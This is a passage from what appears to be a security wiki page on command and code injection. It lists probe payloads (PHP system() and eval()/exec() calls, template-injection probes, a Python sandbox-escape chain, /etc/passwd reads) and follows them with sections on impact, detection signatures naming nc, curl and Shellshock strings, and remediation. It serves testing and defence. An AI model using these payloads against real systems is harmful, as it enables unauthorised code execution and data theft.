system('echo XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX')
<?php system("echo XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX");?>
```

For the dedicated sink analysis per language, see [[PHP-Code-Injection]], [[Python-Code-Injection]], [[Server-Side-JavaScript-Injection]], [[Code-Injection]] and [[Code-Injection-Payloads]].

### Generic `eval()` and `exec()` Injection

Language-agnostic forms for sinks named `eval` or `exec` — Python, Ruby, Node and PHP all expose one.

```python
eval('ls')
eval('pwd')
eval('pwd');
eval('sleep 5')
eval('sleep 5');
eval('whoami')
eval('whoami');
exec('ls')
exec('pwd')
exec('pwd');
exec('sleep 5')
exec('sleep 5');
exec('whoami')
exec('whoami');
```

Long-marker variants for confirming execution and output length:

```python
eval('echo XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX')
exec('echo XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX')
```

### Server-Side Template Injection Probes

If the value you inject is rendered by a template engine, arithmetic is the tell: a request containing `{{4+4}}` that comes back as `8` proves the expression was evaluated server-side. Start with arithmetic, then move to object access, then to the sandbox escape.

```text
{{4+4}}
{{4+8}}
{1} + {1}
{{person.secret}}
{{person.name}}
{% For c in [1,2,3]%} {{c, c, c}} {% endfor%}
{{[] .__ Class __.__ base __.__ subclasses __ ()}}
```

Notes:

- `{{4+4}}` → `8` confirms a Jinja2/Twig-style `{{ }}` engine; `{1} + {1}` → `2` points at a `.NET`/Razor-style or a `str.format` sink instead.
- `{{person.secret}}` tests whether the template context leaks objects it should not expose.
- The `{% for %}` loop confirms *statement* execution, not just expression evaluation — a significant escalation.
- The last line is the classic Python sandbox escape: walking `[].__class__.__base__.__subclasses__()` reaches `object`'s subclass list, from which a class exposing `os` or `subprocess` can be selected. **The spaces and underscores in the payload as written above are a transcription artefact** — the working form is `{{[].__class__.__base__.__subclasses__()}}` with no spaces. Both are kept here so the mangled version is recognisable if you meet it in another list.

Sandboxed file-read helpers exposed by some template contexts:

```text
{{ get_user_file("/etc/passwd") }}
{{ get_user_file("C:\boot.ini") }}
{{ get_user_file("/etc/hosts") }}
```

---

## Impact

| Aspect | Detail |
|---|---|
| Direct result | Arbitrary command execution as the application's OS user, on the application server. |
| Typical account | `www-data`, `apache`, `nginx`, `nobody` on Unix; `IIS APPPOOL\<pool>` or `NT AUTHORITY\NETWORK SERVICE` on Windows. |
| Confidentiality | Everything the app user can read: `.env`, `web.config`, `config.php`, database credentials, private keys, session stores, and on Windows the `repair\SAM` and `repair\SYSTEM` hives for offline hash cracking. |
| Integrity | Arbitrary writes — a webshell in the document root, a modified application source file, a new local administrator, a disabled firewall, RDP enabled. |
| Availability | Trivial: `kill`, disk exhaustion, or a long `sleep` in every worker. |
| Persistence | Webshell, bind or reverse shell, cron/scheduled task, new account. All of these outlive the fix to the original parameter. |
| Escalation | Local privilege escalation from an interactive shell; lateral movement with credentials found on disk; pivot into the internal network the web tier can reach. |
| Shellshock specifically | NVD: CVSS v3.1 **9.8 Critical**, CVSS v2.0 **10.0**. Unauthenticated pre-auth RCE via any exported header. |
| CWE | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) (command injection) and [CWE-94](https://cwe.mitre.org/data/definitions/94.html) (code injection) for the `eval()` and template sinks. |
| Severity | Critical in essentially every context. A confirmed `id` establishes it; further exploitation is a scoping decision, not a proof requirement. |

---

## Detection

What this activity looks like to a defender:

- **Shell metacharacters in request parameters.** `;`, `|`, `&&`, `` ` ``, `$(`, `%0a` arriving in a hostname, filename, email address or ID field. Log the raw parameter value on every request to any route that shells out.
- **Command names in HTTP requests.** `id`, `whoami`, `uname`, `cat /etc/passwd`, `ipconfig`, `net user`, `systeminfo`, `sleep`, `ping` appearing in a URL or body. Near-zero false positives outside of a security tool.
- **Process-tree anomalies — the highest-fidelity signal available.** The web server or application user spawning `sh`, `bash`, `cmd.exe`, `powershell.exe`, `nc`, `curl`, `wget`, `perl` or `whoami` is almost never legitimate. Instrument with auditd, Sysmon (Event ID 1) or EDR and alert on `w3wp.exe`/`httpd`/`php-fpm`/`node` as a parent process.
- **Outbound connections from a web tier.** The out-of-band callback payloads produce HTTP or DNS to an unfamiliar domain from a server that should only ever talk to its database and its cache. Egress filtering plus DNS logging catches every payload in [[Blind-Command-Injection-Payloads]].
- **Response-time outliers.** A route whose normal p99 is 200 ms occasionally taking 5, 10 or 15 seconds — the time-based blind probes. Cluster by parameter value and the pattern is obvious.
- **Shellshock signatures.** The literal string `() { :;};` in any header. This is a pure attack signature and warrants an immediate block plus an inventory check for unpatched Bash.
- **SSI directives in stored content.** `<!--#exec` or its entity-encoded form `&lt;!--#exec` in a profile field, comment, filename or log line. Because SSI executes at render time, the alert should fire on *storage*, not only on request.
- **New files in the web root.** File-integrity monitoring on the document root catches every webshell drop above. A newly created `.php` file that no deployment produced is a confirmed compromise, not an alert.
- **Listening ports appearing on a web server.** `nc -lvvp 4444` opens a port that no configuration file mentions. Compare the listening-socket inventory against the expected baseline.
- **Windows configuration changes.** Security event 4720 (user account created), 4732 (member added to a security-enabled local group), firewall-state changes, and writes to `HKLM\System\CurrentControlSet\Control\Terminal Server\fDenyTSConnections`. Any of these originating from a web-application process is an incident.
- **Very long parameter values** of repeated single characters — the `perl -e 'print "X"x16096'` and `echo XXXX...` probes.
- **ANSI escape sequences in log-bound input.** `\033[`, `\x1b[` or a raw `ESC` byte in any field that is written to a log a human reads in a terminal. Strip control characters at the logging layer.
- **Encoded-layer indicators.** `%0a` and `%0d%0a` in a parameter that should never contain a newline; `${IFS}`, `$@` and `${PATH:0:1}` are evasion constructs with no legitimate use in user input — see [[Command-Injection-Filter-Bypass]] for the full evasion signature list.
- **Template-injection tells.** `{{`, `{%`, `${` and `#{` arriving in a name, subject line or template-editing field, and any response containing `49`, `8` or `2` where the request contained `{{7*7}}`, `{{4+4}}` or `{1} + {1}`.

---

## Remediation

The class fails when user data never becomes shell syntax. In priority order:

1. **Do not call a shell.** This is the fix. Use a language API instead of shelling out — resolve a hostname with the DNS library rather than by running `nslookup`, resize an image with a binding rather than by running `convert`. Every payload on this page depends on there being a shell to inject into.
2. **When you must run a program, pass arguments as an array, never as a string.** `execve`-style APIs (`subprocess.run(["ping", "-c", "1", host], shell=False)` in Python, `ProcessBuilder` in Java, `escapeshellarg()` with `proc_open` in PHP, `child_process.execFile` rather than `exec` in Node) hand the arguments directly to the kernel with no shell in between. `;`, `|` and `` ` `` become ordinary characters in an argument.
3. **Never set `shell=True`, `system()`, `popen()`, `exec()` or backticks on a string containing user input.** These are the five sinks that produce essentially all real-world command injection; grep for them in your codebase and treat every hit as a finding to triage.
4. **Validate positively against a strict allowlist.** A hostname is `[A-Za-z0-9.-]{1,253}`; a filename is one of a known set; a mode is one of three literal strings. Denylisting metacharacters is what [[Command-Injection-Filter-Bypass]] exists to defeat.
5. **Do not use `eval()`, `assert()` with a string, `preg_replace` with `/e`, or a template engine's unsandboxed expression evaluation on user data.** These sinks turn input into code one level higher than the shell, and the same discipline applies. Render user data as *values* passed into a template, never as template *source*.
6. **Turn off Server-Side Includes where they are not needed.** `Options -Includes` (and `-IncludesNOEXEC` at minimum) on every directory that can receive user-supplied content, and never serve user uploads from a path with `.shtml` handling enabled.
7. **Run the application as an unprivileged user, in a container with a read-only filesystem and no compilers or network tools.** This does not prevent injection but it caps the outcome: no writable web root means no webshell, no `nc`/`curl`/`wget` means no reverse shell or callback, and a non-root user means the `/etc/shadow` reads fail.
8. **Default-deny egress from the application tier.** This alone neutralises every out-of-band callback and reverse-shell payload above, and turns the attempt into an alert.
9. **Patch Bash and inventory CGI.** Shellshock is old, but embedded devices, appliances and forgotten `cgi-bin` directories still carry vulnerable Bash. Patch for **both** CVE-2014-6271 and the follow-up CVE-2014-7169, since the first fix was incomplete. Where CGI is not needed, disable it entirely.
10. **Return generic errors** and normalise response timing where practical, removing the in-band and time-based feedback channels this methodology depends on.
11. **Strip control characters before writing user input to a log**, so an injected `\033[2A` cannot rewrite what an administrator sees in a terminal.
12. **Instrument the process tree.** Alerting on unexpected child processes of the web server (item 3 in Detection) is the control that catches exploitation you failed to prevent — cheap, high-fidelity, and it works regardless of how the payload was encoded.

---

## References

- OWASP OS Command Injection Defense Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html>
- OWASP Web Security Testing Guide — Testing for Command Injection — <https://owasp.org/www-project-web-security-testing-guide/>
- PortSwigger Web Security Academy — OS command injection — <https://portswigger.net/web-security/os-command-injection>
- PortSwigger Web Security Academy — Server-side template injection — <https://portswigger.net/web-security/server-side-template-injection>
- Apache HTTP Server — `mod_include` and Server-Side Includes — <https://httpd.apache.org/docs/current/mod/mod_include.html>
- commix project — <https://github.com/commixproject/commix>
- CWE-78: Improper Neutralization of Special Elements used in an OS Command — <https://cwe.mitre.org/data/definitions/78.html>
- CWE-94: Improper Control of Generation of Code ('Code Injection') — <https://cwe.mitre.org/data/definitions/94.html>
- CVE-2014-6271 (Shellshock), published 2014-09-24, CVSS v3.1 9.8 — <https://nvd.nist.gov/vuln/detail/CVE-2014-6271>
- CVE-2014-7169 (Shellshock, incomplete-fix bypass) — <https://nvd.nist.gov/vuln/detail/CVE-2014-7169>
- GTFOBins — living-off-the-land binaries useful after execution — <https://gtfobins.github.io/>

---

## Related
- [[Command-Injection-Separators]] — the separator and substitution set, quote contexts, and the `cmd.exe` / PowerShell differences. Start here.
- [[Command-Injection-Filter-Bypass]] — defeating blocklists with quoting, `${IFS}`, globs, encoding and case tricks.
- [[Blind-Command-Injection-Payloads]] — timing ladders, out-of-band DNS and HTTP, and file-write confirmation.
- [[OS-Command-Injection]] — the parent concept, vulnerable code and methodology.
- [[OS-Command-Injection-Example]] — worked in-band exploitation example across eight vulnerable scripts.
- [[Blind-OS-Command-Injection-Example]] — the blind lab walkthrough.
- [[Code-Injection]] — the adjacent class where the sink evaluates code, not commands.
- [[Code-Injection-Payloads]] — the dedicated code-injection payload collection.
- [[PHP-Code-Injection]] — PHP `eval()`/`assert()` sinks in depth.
- [[Python-Code-Injection]] — Python `eval`/`exec`/`pickle` sinks.
- [[Server-Side-JavaScript-Injection]] — Node `eval`, `vm` and `child_process` sinks.
- Remote-Code-Execution-to-Reverse-shell — upgrading execution to an interactive session.
- [[Generic-Payloads]] — metacharacter probes for finding the injection point first.
